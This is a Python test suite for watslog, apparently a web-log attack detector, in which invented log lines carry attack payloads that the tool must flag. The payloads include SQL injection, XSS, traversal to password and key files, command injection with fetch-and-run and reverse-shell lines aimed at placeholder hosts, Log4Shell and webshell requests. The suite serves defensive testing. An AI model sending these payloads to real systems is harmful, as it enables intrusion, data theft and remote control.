#!/usr/bin/env python3
"""Automatic tests of watslog. Run them after every change:

    python3 test_watslog.py

Each test writes a small invented log, runs watslog on it and compares the answer with what we already know.
Nothing here touches the network. When a rule changes on purpose, change the test with it.

A test that passes does not mean that every attack is found: the class KnownGaps keeps attacks that watslog still
cannot see. They count as "expected failures". When a new version starts to see one, Python warns you.

The list of subjects follows the OWASP Web Security Testing Guide (input validation, authentication, configuration)
and attacks that public honeypots reported in 2026.
"""
import contextlib
import gzip
import io
import os
import re
import subprocess
import sys
import tempfile
import time
import unittest
import zlib
from datetime import datetime, timedelta

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
sys.dont_write_bytecode = True
import watslog  # noqa: E402

FIREFOX = "Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0"
VISITOR, ATTACKER = "192.0.2.10", "203.0.113.5"       # addresses reserved for examples


def line(second, request, status=200, size=1000, ip=ATTACKER, agent=FIREFOX, referer="-", user="-"):
    when = datetime(2026, 12, 20, 10) + timedelta(seconds=second)
    return f'{ip} - {user} [{when:%d/%b/%Y:%H:%M:%S} +0000] "{request} HTTP/1.1" {status} {size} "{referer}" "{agent}"\n'


NORMAL = [line(i * 30, f"GET /p{i % 4}.html", ip=VISITOR) for i in range(20)]


class Base(unittest.TestCase):
    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.folder = folder.name

    def write(self, lines):
        name = os.path.join(self.folder, "access.log")
        with open(name, "w", encoding="utf-8") as f:
            f.writelines(lines)
        return name

    def load(self, lines):
        return watslog.load(self.write(lines), None, None, None)

    def kinds(self, lines):
        log = self.load(lines)
        return {f.kind for f in watslog.all_findings(log.requests, log.baseline)}

    def run_tool(self, *words):
        """Runs the real command, the way a person does."""
        done = subprocess.run([sys.executable, os.path.join(HERE, "watslog.py"), *words], capture_output=True,
                              text=True, encoding="utf-8", timeout=60, env=dict(os.environ, PYTHONIOENCODING="utf-8"))
        self.assertNotIn("Traceback", done.stderr)
        return done.stdout + done.stderr

    def report(self, lines):
        return self.run_tool(self.write(lines))


class NormalUse(Base):
    """People who did nothing wrong must not be accused."""

    def quiet(self, lines):
        self.assertEqual(self.kinds(lines), set())

    def test_plain_visit(self):
        self.quiet(NORMAL)

    def test_wordpress_panel_left_open(self):
        self.quiet([line(i * 15, "POST /wp-admin/admin-ajax.php", size=60) for i in range(120)])

    def test_wordpress_administrator_logging_in(self):
        self.assertNotIn("probe", self.kinds([
            line(0, "GET /wp-admin/", 302), line(1, "GET /wp-login.php"), line(9, "POST /wp-login.php", 302)]))

    def test_saving_many_products(self):
        self.quiet([line(i * 12, "POST /admin/products/save", 302, 0) for i in range(25)])

    def test_file_names_that_look_like_email(self):
        self.quiet([line(0, "GET /img/logo@2x.png"), line(1, "GET /npm/vue@3.4.21/dist/vue.js")])

    def test_search_engine_reading_pages(self):
        self.quiet([line(i * 5, f"GET /blog?page={i}") for i in range(1, 41)])

    def test_ordinary_text(self):
        for url in ("/search?q=rock+%26+roll", "/search?q=cats'+and+dogs", "/search?q=C%23+--+java",
                    "/search?q=it's+--+ok", "/?q=O'Brien", "/?next=/home/", "/?q=rock'n'roll", "/blog/order-by-5"):
            with self.subTest(url):
                self.quiet([line(0, "GET " + url)])

    def test_files_meant_for_visitors(self):
        for path in ("/plugin.zip", "/id_rsa.pub", "/.env.example", "/thumbs.db", "/report.pdf", "/users.json"):
            with self.subTest(path):
                self.quiet([line(0, "GET " + path)])

    def test_many_people_logging_in(self):
        lines = []
        for i in range(60):
            ip = f"192.0.2.{i + 1}"
            lines += [line(i * 4, "GET /login", ip=ip), line(i * 4 + 1, "POST /login", 302, 0, ip=ip),
                      line(i * 4 + 2, "GET /account", ip=ip)]
        self.quiet(sorted(lines, key=lambda x: x.split("[")[1]))


    def test_more_ordinary_addresses(self):
        for url in ("/w?style=%7B%22color%22:%22%23fff%22%7D", "/search?q=%22%23beach%22",
                    "/?utm_campaign=%7B%7Bcampaign.name%7D%7D", "/ajax.php?cmd=refresh", "/team?secretary=ana",
                    "/login?reset_password=success", "/login?show_password=1", "/?price[gte]=10&price[lte]=50",
                    "/search?q=select+a+union+member+from+the+list", "/search?q=sleep+(8+hours)",
                    "/search?q=Select+the+best+option+(new)", "/search?q=5+and+6", "/jobs?q=javascript:+junior",
                    "/wp-json/oembed/1.0/embed?url=https://site.com/post.php", "/img?src=https://cdn.site.com/a.jpg",
                    "/search?q=drop+shipping+table", "/search?q=what+is+the+id;+thanks", "/open?dir=/opt/",
                    "/api?date=2026-12-20T10:00:00&tz=-03:00", "/order/12345678", "/search?q=caf%C3%A9+%26+p%C3%A3o",
                    "/search?q=100%25+cotton", "/list?sort=name&order=by&group=by", "/search?q=C%2B%2B+(2nd+edition)",
                    "/p?uname=ana&id=5", "/track?card=visa", "/?ticket=4312"):
            with self.subTest(url):
                self.quiet([line(0, "GET " + url)])

    def test_downloads_with_common_words(self):
        for path in ("/downloads/db-browser.zip", "/files-guide/config-guide.zip", "/photos/old-town.zip",
                     "/downloads/www-icons.zip", "/talks/keynote.key", "/docs/changelog.log", "/games/mod.ini"):
            with self.subTest(path):
                self.quiet([line(0, "GET " + path)])

    def test_programs_of_the_site_in_image_folders(self):
        for path in ("/images/captcha.php", "/img/thumb.php?src=a.jpg", "/files/download.php?id=33",
                     "/media/player.aspx?v=2", "/uploads/index.php", "/cache/style.php"):
            with self.subTest(path):
                self.quiet([line(0, "GET " + path)])

    def test_browser_details_that_look_like_commands(self):
        """The language of a phone in Indonesia is "id"."""
        for agent in ("Opera/9.80 (S60; SymbOS; Opera Mobi/23.348; U; id) Presto/2.5.25 Version/10.54",
                      "Mozilla/5.0 (Linux; U; Android 4.0; id; GT-1) Safari/534", "Phone; id; rest", "Phone (X; ps; ls; id",
                      "Mozilla/5.0 (X11; type 4) Gecko", "Mozilla/5.0 (Linux; Android 5.0; VEGA IRON Build/A) Mobile"):
            with self.subTest(agent):
                self.quiet([line(i * 9, f"GET /p{i % 3}", agent=agent) for i in range(5)])

    def test_forms_with_names_close_to_login(self):
        for path in ("/designing", "/assign_info", "/blog_info", "/log_out", "/users/sign_out"):
            with self.subTest(path):
                self.quiet([line(i * 8, "POST " + path) for i in range(30)])

    def test_office_behind_one_address(self):
        self.quiet([line(i * 6, "POST /login", 302, 0, agent=f"{FIREFOX} {i}") for i in range(40)])

    def test_server_that_only_does_login(self):
        lines = []
        for i in range(60):
            lines += [line(i * 4, "GET /login", ip=f"192.0.2.{i + 1}"),
                      line(i * 4 + 2, "POST /login", 302, 0, ip=f"192.0.2.{i + 1}")]
        self.quiet(lines)

    def test_programs_renewing_their_access(self):
        self.quiet([line(i * 10, "POST /oauth/token") for i in range(25)])
        self.quiet([line(i * 4, "POST /oauth/token", ip=f"192.0.2.{i + 1}") for i in range(60)])

    def test_expired_session_asking_again(self):
        self.quiet([line(i * 10, "GET /api/notifications", 401, 20) for i in range(40)])

    def test_forms_that_are_not_login(self):
        for path in ("/api/verify-address", "/contact", "/cart/add", "/logout", "/author/save", "/search"):
            with self.subTest(path):
                self.quiet([line(i * 8, "POST " + path) for i in range(30)])

    def test_shared_folder(self):
        self.quiet([line(i * 30, "PROPFIND /remote.php/dav/", 207, 900) for i in range(50)])

    def test_a_few_broken_links_a_day(self):
        self.quiet([line(i * 3600, f"GET /old-page-{i}", 404) for i in range(25)])

    def test_monitoring(self):
        self.quiet([line(i * 30, "HEAD /", agent="curl/8.5.0") for i in range(300)])


class Attacks(Base):
    CASES = {
        "sqli": ["/p?id=1%27+UNION+SELECT+1,2--+-", "/p?id=1/**/UNION/**/SELECT/**/1,2", "/p?id=1;SELECT+pg_sleep(5)",
                 "/p?id=1%27+OR+%271%27=%271", "/p?id=1%27)+OR+(%271%27=%271", "/p?id=1+ORDER+BY+5", "/p?id=1%27"],
        "xss": ["/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "/s?q=%3Cdetails+open+ontoggle=alert(1)%3E",
                "/s?q=%3Ciframe+src=//x%3E", "/s?q=%22+autofocus+onfocus=alert(1)+x=%22"],
        "traversal": ["/f?n=../../../etc/passwd", "/f?n=..%252f..%252fetc%252fpasswd", "/f?n=....//....//config.php",
                      "/f?n=../config.php", "/f?n=/var/log/apache2/access.log"],
        "command": ["/ping?h=1;id", "/ping?h=1|/bin/cat+/etc/issue", "/ping?h=1%0aid", "/ping?h=$(whoami)",
                    "/ping?h=;cat$%7BIFS%7Dx", "/ping?h=;python3+-c+1"],
        "ssrf": ["/x?url=http://169.254.169.254/latest/", "/x?url=http://172.16.0.5/"],
        "ssti": ["/x?n=%7B%7B7*7%7D%7D"],
        "log4shell": ["/x?n=$%7Bjndi:ldap://e/a%7D"],
        "webshell": ["/uploads/x.php?cmd=id"],
        "crlf": ["/x?u=%0d%0aSet-Cookie:a=b"],
    }
    # A second list, by subject. Each line is a different way to do the same attack.
    MORE = {
        "sqli": [
            "/p?id=1+UNION+ALL+SELECT+NULL,NULL,version()", "/p?id=1+UNION+DISTINCT+SELECT+1,2",
            "/p?id=1+uNiOn+SeLeCt+1", "/p?id=1+/*!50000union*/+/*!50000select*/+1", "/p?id=1%250aUNION%250aSELECT+1",
            "/p?id=-1)+OR+(1=1", "/p?id=1+OR+1+LIKE+1", "/p?id=1+OR+NOT+5=5--", "/p?id=1%27+AND+%27a%27=%27a",
            "/p?user=admin%27--", "/p?user=admin%27%23", "/p?id=1%27+HAVING+1=1--", "/p?id=1+GROUP+BY+3--",
            "/p?id=1+AND+SLEEP(5)", "/p?id=1;WAITFOR+DELAY+%270:0:5%27--", "/p?id=1+AND+BENCHMARK(5000000,MD5(1))",
            "/p?id=1+AND+7=(SELECT+COUNT(*)+FROM+GENERATE_SERIES(1,5000000))",
            "/p?id=1+AND+7=DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),5)",
            "/p?id=1+AND+ASCII(SUBSTRING((SELECT+pass+FROM+users+LIMIT+1),1,1))%3E64",
            "/p?id=1+AND+(SELECT+(CASE+WHEN+(1=1)+THEN+1+ELSE+0+END))=1", "/p?id=1+AND+UPDATEXML(1,CONCAT(0x7e,1),1)",
            "/p?id=1%27||(SELECT+1+FROM+dual)||%27", "/p?id=1;DROP+TABLE+users", "/p?id=1;EXEC+xp_cmdshell(%27dir%27)",
            "/p?id=1;INSERT+INTO+users+VALUES(1)", "/p?id=1+INTO+OUTFILE+%27/tmp/x%27", "/p?id=LOAD_FILE(%27/etc/x%27)",
            "/p?t=information_schema.tables", "/p?t=sqlite_master", "/p?id=1+AND+@@version%3E0", "/item/1%27%20OR%201=1--"],
        "xss": [
            "/s?q=%3CScRiPt%20src=//x.example%3E", "/s?q=%3Cbody/onload=alert(1)%3E", "/s?q=%3Csvg/onload=alert(1)%3E",
            "/s?q=%3Cimg+src=x+onerror=alert%601%60%3E", "/s?q=%3Cobject+data=//x%3E", "/s?q=%3Cembed+src=//x%3E",
            "/s?q=%3Ca+href=data:text/html;base64,eA==%3E", "/s?q=%3Ca+href=%22javascript:alert(1)%22%3E",
            "/s?q=%27;alert(1)//", "/s?q=%22%3E%3Cimg+src=x+onerror=prompt(1)%3E", "/s?q=%3Cmath%3E%3Cmtext%3E",
            "/s?q=%3Cvideo+onloadstart=alert(1)%3E", "/s?q=%3Cinput+onfocus=alert(1)+autofocus%3E",
            "/s?q=document.cookie", "/s?q=String.fromCharCode(88)", "/s?q=%253Cscript%253Ealert(1)",
            "/s?q=%uff1cscript%uff1ealert(1)", "/s?q=%3Ciframe+srcdoc=x%3E", "/%3Cscript%3Ealert(1)%3C/script%3E"],
        "traversal": [
            "/f?n=../../../../etc/shadow", "/f?n=%2e%2e%2f%2e%2e%2fetc/passwd", "/f?n=..%5c..%5cboot.ini",
            "/f?n=%c0%ae%c0%ae/%c0%ae%c0%ae/etc/x", "/f?n=/etc/passwd%00.jpg", "/f?n=file:///etc/hosts",
            "/f?n=/proc/self/environ", "/f?n=php://filter/convert.base64-encode/resource=index.php",
            "/f?n=C:%5CWindows%5Cwin.ini", "/WEB-INF/web.xml", "/app/..;/manager/html", "/static/../../../../etc/issue",
            "/@fs/etc/passwd?raw", "/f?n=/root/.ssh/id_rsa", "/cgi-bin/.%2e/.%2e/.%2e/bin/sh"],
        "command": [
            "/ping?h=;nslookup+x.example", "/ping?h=;sleep+5", "/ping?h=|type+c:%5Cx", "/ping?h=%26+dir",
            "/ping?h=$(curl+x.example)", "/ping?h=%60id%60", "/ping?h=;/bin/bash+-i", "/ping?h=;nc+-e+/bin/sh+1+2",
            "/ping?h=;echo+x", "/ping?h=;env;", "/ping?h=%26%26+cat+/etc/hosts", "/ping?h=||+whoami",
            "/ping?h=;wget+http://x.example/a+-O-|sh", "/ping?h=;rm+-rf+/tmp/x", "/ping?h=;chmod+777+/tmp/x",
            "/ping?h=;perl+-e+1", "/ping?h=|powershell+-enc+x", "/ping?h=cmd.exe+/c+dir",
            "/ping?h=;bash+-i+%3E%26+/dev/tcp/192.0.2.1/9"],
        "code": [
            "/x?c=phpinfo()", "/x?c=system(%27id%27)", "/x?c=eval($_POST%5B1%5D)", "/x?c=base64_decode(%27eA%27)",
            "/index.php?s=/index/%5Cthink%5Capp/invokefunction&function=call_user_func_array",
            "/index.php?lang=../../usr/local/lib/php/pearcmd&+config-create+/", "/x?d=O:8:%22stdClass%22:0:%7B%7D",
            "/x?f=data://text/plain;base64,eA==", "/x?f=phar://a.phar/b", "/x?class.module.classLoader.resources=1",
            "/x?n=%25%7B(%23cmd=%27id%27)%7D", "/x?n=java.lang.Runtime.getRuntime()", "/x?o=rO0ABXNyABFq",
            "/x?__proto__[admin]=1", "/x?n=require(%27child_process%27)", "/x?n=__import__(%27os%27)"],
        "ssti": ["/x?n=$%7B7*7%7D", "/x?n=%7B%7Bconfig%7D%7D", "/x?n=%7B%7B%27%27.__class__%7D%7D",
                 "/x?n=%3C%25=7*7%25%3E", "/x?n=%23%7B7*7%7D", "/x?n=%7B%7Bself.x()%7D%7D"],
        "ssrf": ["/x?url=http://127.0.0.1/admin", "/x?url=http://localhost:8080/", "/x?url=http://[::1]/",
                 "/x?url=http://2130706433/", "/x?url=http://127.1/", "/x?url=http://192.168.0.1/",
                 "/x?url=gopher://x.example/", "/x?url=http://a@127.0.0.1/", "/x?cb=http://metadata.google.internal/"],
        "nosqli": ["/x?user[$ne]=a", "/x?user[$regex]=.*", "/x?q=%7B%22$gt%22:%22%22%7D", "/x?q=%7B%22$where%22:1%7D"],
        "ldap": ["/x?u=*)(uid=*", "/x?u=admin)(%26)", "/x?u=*)(|(uid=*"],
        "xxe": ["/x?d=%3C!DOCTYPE+a+[%3C!ENTITY+b+SYSTEM+%22file:///x%22%3E]%3E", "/x?d=%3C!ENTITY+a+%22b%22%3E"],
        "ssi": ["/x?n=%3C!--%23exec+cmd=%22id%22--%3E", "/x?n=%3C!--%23include+file=%22x%22--%3E"],
        "rfi": ["/x?page=http://x.example/a.txt", "/x?file=https://x.example/shell.php?", "/x?inc=ftp://x.example/a"],
        "redirect": ["/x?next=//x.example/", "/x?url=/%5Cx.example/", "/x?return=https:x.example/"],
        "crlf": ["/x%0d%0aLocation:%20http://x.example", "/x?a=b%0d%0a%0d%0aHTTP/1.1%20200%20OK", "/x?a=%250d%250aX-A:1"],
        "phpcgi": ["/index.php?-s", "/?-d+allow_url_include%3d1+-d+auto_prepend_file%3dphp://input"],
        "webshell": ["/c99.php", "/wso.php", "/wp-content/uploads/2026/12/a.php", "/x.jsp?cmd=whoami",
                     "/a.php?exec=cat+/x", "/uploads/avatar.phtml"],
        "log4shell": ["/x?n=$%7B$%7Blower:j%7Dndi:ldap://x%7D", "/x?n=$%7B$%7B::-j%7Dndi:rmi://x%7D"],
    }

    def check(self, kind, urls):
        for url in urls:
            with self.subTest(url):
                self.assertIn(kind, self.kinds(NORMAL + [line(700, "GET " + url)]))

    def test_known_attacks(self):
        for kind, urls in self.CASES.items():
            self.check(kind, urls)

    def test_attack_in_the_program_name(self):
        for kind, agent in (("logpoisoning", "<?php system($_GET[1]); ?>"), ("shellshock", "() { :; }; /bin/id"),
                            ("log4shell", "${jndi:ldap://x/a}"), ("sqli", "Mozilla' OR 1=1--"),
                            ("command", "Mozilla/5.0 (X11); wget http://x.example/a"), ("command", "a$(id)"),
                            ("xss", "<script>alert(1)</script>")):
            with self.subTest(agent):
                self.assertIn(kind, self.kinds(NORMAL + [line(700, "GET /", agent=agent)]))

    def test_attack_in_the_referer(self):
        self.assertIn("log4shell", self.kinds(NORMAL + [line(700, "GET /", referer="${jndi:ldap://x/a}")]))

    def test_tools_by_name(self):
        for agent in ("sqlmap/1.8", "Mozilla/5.00 (Nikto/2.5.0)", "gobuster/3.6", "WPScan v3.8", "Nuclei - x",
                      "Mozilla/5.0 (compatible; Nmap Scripting Engine)", "libredtail-http", "Fuzz Faster U Fool v2",
                      "feroxbuster/2.10", "Wapiti", "dirsearch"):
            with self.subTest(agent):
                self.assertIn("tool", self.kinds([line(0, "GET /", agent=agent)]))

    def test_bots_looking_for_panels(self):
        paths = ["/wp-login.php", "/phpmyadmin/", "/.env", "/.git/config", "/manager/html",
                 "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/containers/json", "/SDK/webLanguage",
                 "/actuator/health", "/geoserver/web/"]
        self.assertIn("probe", self.kinds([line(i, "GET " + p, 404) for i, p in enumerate(paths)]))

    def test_unusual_methods(self):
        for request in ("TRACE /", "PUT /shell.php", "DEBUG /", "CONNECT x.example:443"):
            with self.subTest(request):
                self.assertIn("method", self.kinds([line(0, request)]))

    def test_too_many_requests(self):
        self.assertIn("volume", self.kinds([line(i // 100, "GET /") for i in range(400)]))

    def test_scan_with_a_false_name(self):
        text = self.report([line(i // 10, f"GET /word{i}", 404, agent=watslog.DIRB_AGENT) for i in range(100)])
        self.assertIn("dirb's default identity", text)

    def test_attack_that_may_have_worked(self):
        text = self.report([line(i, "GET /p?id=1", size=900 + i) for i in range(5)]
                           + [line(10, "GET /p?id=1%27", 500), line(12, "GET /p?id=1+UNION+SELECT+1,2", size=30000)])
        self.assertIn("CONFIRM FIRST: 2 signs", text)

    def test_attack_that_was_refused(self):
        self.assertNotIn("CONFIRM FIRST", self.report([line(0, "GET /p?id=1+UNION+SELECT+1,2", 403, 200)]))

    def test_unknown_types_are_not_lost(self):
        """Every attack type needs a name, an explanation for the PDF and an example here."""
        for kind, _, _ in watslog.ATTACKS:
            with self.subTest(kind):
                self.assertIn(kind, watslog.ADVICE)
                self.assertTrue(kind in self.CASES or kind in self.MORE)

    def test_scan(self):
        self.assertIn("scan", self.kinds([line(i // 5, f"GET /word{i}", 404) for i in range(80)]))

    def test_enumeration(self):
        self.assertIn("enumeration", self.kinds([line(i, f"GET /invoice/{i}") for i in range(1, 41)]))


def add_attack_tests():
    """One test for each type, so the result says which type broke."""
    for kind, urls in Attacks.MORE.items():
        def test(self, kind=kind, urls=urls):
            self.check(kind, urls)
        setattr(Attacks, f"test_more_{kind}", test)


add_attack_tests()


class KnownGaps(Base):
    """Attacks that watslog does not see today. Each one is a limit of the log or a rule still to be written."""

    @unittest.expectedFailure
    def test_attack_inside_a_form(self):
        """The log does not keep what a POST sends."""
        self.assertIn("sqli", self.kinds(NORMAL + [line(700, "POST /product")]))

    @unittest.expectedFailure
    def test_remote_file_without_a_known_ending(self):
        self.assertIn("rfi", self.kinds(NORMAL + [line(700, "GET /p?file=http://x.example/s")]))

    @unittest.expectedFailure
    def test_command_word_alone(self):
        """?name=env can be a command or an ordinary word."""
        self.assertIn("command", self.kinds(NORMAL + [line(700, "GET /p?name=env")]))

    @unittest.expectedFailure
    def test_redirect_to_a_complete_address(self):
        """The log does not say the name of the site, so an address of another site looks the same as its own."""
        self.assertIn("redirect", self.kinds(NORMAL + [line(700, "GET /login?next=https://x.example/")]))

    @unittest.expectedFailure
    def test_slow_password_attack(self):
        self.assertIn("bruteforce", self.kinds([line(i * 400, "POST /login", size=400) for i in range(200)]))


class ServedFiles(Base):
    FILES = ("site-backup.zip backup.tar.gz .aws/credentials .ssh/id_rsa id_rsa actuator/env actuator/heapdump "
             "wp-config.php~ wp-config.php.txt data.db app.config config.ini web.config db%2Esql DB.SQL users.csv "
             "dump.sql.zip .env .env.production .git/config .DS_Store .svn/entries wordpress.zip backup/2026-12-01.zip "
             "company.com.zip html.tar.gz db.zip my_bkp.rar .kube/config docker-compose.yml service-account.json "
             "dump.rdb terraform.tfstate server.key private.pem .htpasswd .npmrc phpinfo.php server-status "
             "storage/logs/app.log wp-config.old settings.php.swp").split()

    def test_alert_when_delivered(self):
        for name in self.FILES:
            with self.subTest(name):
                self.assertIn("exposed", self.kinds(NORMAL + [line(700, f"GET /{name}")]))

    def test_no_alert_when_missing(self):
        for name in self.FILES:
            with self.subTest(name):
                self.assertNotIn("exposed", self.kinds(NORMAL + [line(700, f"GET /{name}", 404)]))


class Logins(Base):
    def level(self, tries):
        log = self.load([line(i, "POST /login", size=400) for i in range(tries)])
        return watslog.find_logins(log.requests)[0].level

    def test_levels(self):
        for tries, level in ((1, "NORMAL"), (2, "NORMAL"), (3, "ATTENTION"), (9, "ATTENTION"), (10, "HIGH"),
                             (19, "HIGH"), (20, "VERY HIGH")):
            with self.subTest(tries):
                self.assertEqual(self.level(tries), level)

    def test_normal_attempts_are_shown(self):
        self.assertIn("[NORMAL] /login: 1 attempt", self.report([line(0, "POST /login")]))

    def test_login_that_worked(self):
        text = self.report([line(i, "POST /login", size=400) for i in range(30)] + [line(31, "POST /login", 302, 0)])
        self.assertIn("Line 31 answered 302 instead of 200", text)

    def test_attack_spread_over_many_addresses(self):
        lines = [line(i * 3, "POST /login", size=400, ip=f"203.0.113.{i}") for i in range(1, 101)]
        text = self.report(lines)
        self.assertIn("PASSWORD ATTACK SPREAD OVER MANY ADDRESSES", text)
        self.assertIn("[HIGH] /login: 100 attempts from 100 addresses", text)
        self.assertIn("[NORMAL] /login: 1 attempt", text)

    def test_levels_need_the_same_five_minutes(self):
        log = self.load([line(i * 200, "POST /login", size=400) for i in range(30)])
        self.assertEqual(watslog.find_logins(log.requests)[0].level, "NORMAL")

    def test_blocked_after_many_attempts(self):
        text = self.report([line(i, "POST /login", size=400) for i in range(12)] + [line(13, "POST /login", 429)])
        self.assertIn("looks like a block", text)

    def test_other_names_for_the_login_page(self):
        for path in ("/users/sign_in", "/sign-in", "/account/log_in", "/log-on", "/app/j_security_check", "/SignIn.aspx"):
            for status in (200, 422):
                with self.subTest(path, status=status):
                    self.assertIn("bruteforce", self.kinds([line(i, "POST " + path, status, 400) for i in range(25)]))

    def test_split_attack_on_a_site_that_redirects_failures(self):
        text = self.report([line(i * 2, "POST /login", 302, 0, ip=f"192.0.2.{i + 1}") for i in range(100)])
        self.assertIn("PASSWORD ATTACK SPREAD OVER MANY ADDRESSES", text)

    def test_browser_password_window(self):
        self.assertIn("bruteforce", self.kinds([line(i, "GET /private/", 401, user="admin") for i in range(25)]))

    def test_leaked_file_before_the_attack(self):
        text = self.report([line(0, "GET /db.sql")] + [line(10 + i, "POST /login", size=400) for i in range(12)])
        self.assertIn("received /db.sql (line 1), which may hold passwords", text)

    def test_site_that_redirects_every_failure(self):
        lines = []
        for i in range(30):
            lines += [line(i * 2, "POST /login", 302, 0), line(i * 2 + 1, "GET /login")]
        self.assertIn("bruteforce", self.kinds(lines))

    def test_api_that_refuses(self):
        self.assertIn("bruteforce", self.kinds([line(i, "POST /api/v1/session", 422) for i in range(30)]))


class Secrets(Base):
    URLS = ["/l?password=Hidden12345", "/r?reset_token=Hidden12345", "/r?authToken=Hidden12345", "/r?sid=Hidden12345",
            "/r?key=Hidden12345", "/cb?code=Hidden12345", "/go?next=%2Flogin%3Fpassword%3DHidden12345",
            "/l?p%61ssword=Hidden12345", "/l?password=abc;Hidden12345", "/l?user%5Bpassword%5D=Hidden12345",
            "/l?user[password]=Hidden12345", "/go?u=http://bob:Hidden12345@h/", "/admin/reset/Hidden12345",
            "/password/reset/Hidden12345?email=a", "/l?data=%7B%22password%22:%22Hidden12345%22%7D",
            "/l?chave=Hidden12345", "/l?segredo=Hidden12345", "/l?ticket=Hidden12345", "/l?pass1=Hidden12345",
            "/l?cvv=Hidden12345", "/l?accessKey=Hidden12345", "/l?SAMLResponse=Hidden12345",
            "/l;jsessionid=Hidden12345", "/l?q=a+password%3DHidden12345", "/l?PASSWORD=Hidden12345"]

    def test_never_shown(self):
        for i, url in enumerate(self.URLS):
            with self.subTest(url):
                name = self.write(NORMAL + [line(700, "GET " + url), line(701, "GET /", referer="http://a" + url)])
                pdf = os.path.join(self.folder, f"{i}.pdf")
                text = self.run_tool(name) + self.run_tool("ip", ATTACKER, name) + self.run_tool("secrets", name)
                self.run_tool("pdf", name, "-o", pdf)
                with open(pdf, "rb") as f:
                    parts = re.findall(rb"stream\r?\n(.*?)\r?\nendstream", f.read(), re.S)
                inside = b"".join(zlib.decompress(p) if p[:1] == b"x" else p for p in parts)
                self.assertIn(b"access.log", inside)          # the PDF text was really read
                self.assertNotIn("Hidden12345", text)
                self.assertNotIn(b"Hidden12345", inside)

    def test_payment_card(self):
        self.assertNotIn("4111111111111111", self.report([line(0, "GET /pay?card=4111111111111111")]))
        self.assertIn("secret", self.kinds([line(0, "GET /pay?card=4111111111111111")]))

    def test_the_rest_of_the_address_stays(self):
        self.assertEqual(watslog.mask("/a?x=1&password=Hidden12345&y=2"), "/a?x=1&password=Hi*****&y=2")

    def test_email_and_cpf(self):
        text = self.report([line(0, "GET /a?u=mary.jones@example.com&cpf=12345678901")])
        self.assertNotIn("mary.jones", text)
        self.assertNotIn("12345678901", text)


class HostileLog(Base):
    """The log holds text written by the attacker."""

    def test_command_in_place_of_the_address(self):
        mark = os.path.join(self.folder, "PWNED")
        evil = f"1.1.1.1;touch${{IFS}}{mark};"
        text = self.report([line(i, "GET /p?id=1%27+UNION+SELECT+1", ip=evil) for i in range(3)])
        self.assertIn("no ready command is shown", text)
        self.assertNotIn("watslog ip 1.1.1.1", text)

    def test_line_made_to_hang(self):
        for text in ("%0a", "%2f*", "%3Ca+", "'", "..", "@a.", "+", "%25"):
            with self.subTest(text):
                start = time.time()
                self.report([line(0, "GET /0?q=" + text * (8000 // len(text)))])
                self.assertLess(time.time() - start, 5)

    def test_long_repetition_after_the_start_of_an_attack(self):
        """An endless repetition in the middle of an attack must not stop the reading. One case per start and filler."""
        starts = set()
        for group in (Attacks.CASES, Attacks.MORE):
            for urls in group.values():
                for url in urls[:4]:
                    text = watslog.unquote_plus(url)
                    starts.update(text[:i] for i in range(4, len(text), 5))
        starts.update(("/?q=<", "/?q=</", "/?q={{", "/?q='", "/?q=("))
        for start in sorted(starts, key=lambda x: (len(x), x)):
            for filler in (" ", "a"):
                url = watslog.unquote_plus(start) + filler * 7900
                begin = time.time()
                watslog.find_attacks.__wrapped__(url, "-", "-")
                if time.time() - begin > 0.5:
                    self.fail(f"slow after {start!r} with {filler!r}")

    def test_many_lines_made_to_be_slow(self):
        """Twice the lines may take twice the time, not four times."""
        shapes = {"POST to different pages": lambda i: line(i // 50, f"POST /x{i}"),
                  "refused users": lambda i: line(i // 50, f"GET /x{i}", 401, user="bob"),
                  "login pages": lambda i: line(i // 50, f"POST /login{i // 4}"),
                  "many addresses": lambda i: line(i // 50, "POST /login", ip=f"10.0.{i // 250}.{i % 250}"),
                  "many programs": lambda i: line(i // 50, "GET /", agent=f"a{i}"),
                  "attacks": lambda i: line(i // 50, f"GET /x{i}?id=1+UNION+SELECT+1", 500 if i % 2 else 200)}
        for name, make in shapes.items():
            with self.subTest(name):
                log = self.load([make(i) for i in range(6000)])
                start = time.time()
                watslog.build_report(log)
                self.assertLess(time.time() - start, 8)

    def test_line_without_end(self):
        name = self.write(NORMAL + ["A" * 3_000_000 + "\n"] + [line(700, "GET /last")])
        text = self.run_tool(name)
        self.assertIn("1 line of 22 not in the expected format", text)
        self.assertIn("Requests:  21", text)

    def test_file_name_with_a_command(self):
        name = os.path.join(self.folder, "a;id;.log")
        os.rename(self.write(NORMAL), name)
        for row in self.run_tool(name).splitlines():
            if row.startswith("    ") and "a;id" in row:
                self.assertRegex(row, r"'[^']*a;id;\.log'")

    def test_terminal_codes_are_removed(self):
        text = self.report([line(0, "GET /p?id=1\x1b[2J%27+UNION+SELECT+1", agent="sqlmap/1.0 \u202e \x9b31m")])
        for code in ("\x1b", "\x9b", "\u202e"):
            self.assertNotIn(code, text)


class Formats(Base):
    def addresses(self, lines):
        return {r.ip for r in self.load(lines).requests}

    def test_address_is_found(self):
        cases = {"site and port": ["site.com:80 " + x for x in NORMAL], "site": ["site.com " + x for x in NORMAL],
                 "proxy list": [x.replace(VISITOR, VISITOR + ", 198.51.100.7") for x in NORMAL],
                 "byte order mark": ["\ufeff" + NORMAL[0]] + NORMAL[1:],
                 "common": [x.split(' "-" ')[0] + "\n" for x in NORMAL]}
        for name, lines in cases.items():
            with self.subTest(name):
                self.assertEqual(self.addresses(lines), {VISITOR})

    def test_compressed_log(self):
        name = os.path.join(self.folder, "access.log.gz")
        with gzip.open(name, "wt", encoding="utf-8") as f:
            f.writelines(NORMAL)
        self.assertIn("Requests:  20,", self.run_tool(name))

    def test_other_line_ends_and_time_zones(self):
        text = self.report([x.replace("\n", "\r\n").replace("+0000", "-0300") for x in NORMAL])
        self.assertIn("Requests:  20,", text)
        self.assertIn("Started:   20 Dec 2026 10:00:00", text)

    def test_ipv6(self):
        self.assertEqual(self.addresses([line(0, "GET /", ip="2001:db8::5")]), {"2001:db8::5"})

    def test_bad_lines_are_counted(self):
        self.assertIn("7 lines of 27 not in the expected format", self.report(NORMAL + ["garbage\n"] * 7))

    def test_wrong_file(self):
